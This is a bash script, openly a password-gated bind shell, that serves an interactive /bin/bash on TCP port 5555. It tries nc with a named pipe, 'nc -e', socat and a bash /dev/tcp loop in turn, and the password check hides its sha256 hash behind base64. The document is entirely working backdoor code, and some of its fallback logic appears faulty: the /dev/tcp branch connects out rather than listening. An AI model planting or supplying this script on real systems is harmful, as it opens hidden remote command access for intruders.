#!/bin/bash
# Bind shell - listens on port 5555

frgYehw=$(echo "MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==" | base64 -d)
if [ "$(echo -n "$1" | sha256sum | cut -d' ' -f1)" != "${frgYehw}" ]; then
    exit 1
fi

PORT=${2:-5555}

# Try netcat-openbsd
if command -v nc &> /dev/null; then
    rm -f /tmp/f; mkfifo /tmp/f
    cat /tmp/f | /bin/bash -i 2>&1 | nc -l -p $PORT > /tmp/f
fi

# Try netcat-traditional  
if [ $? -ne 0 ]; then
    nc -l -p $PORT -e /bin/bash
fi

# Try socat
if [ $? -ne 0 ] && command -v socat &> /dev/null; then
    socat TCP-LISTEN:$PORT,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
fi

# Try pure bash
if [ $? -ne 0 ]; then
    while true; do
        bash -i >& /dev/tcp/0.0.0.0/$PORT 0>&1
        sleep 1
    done
fi
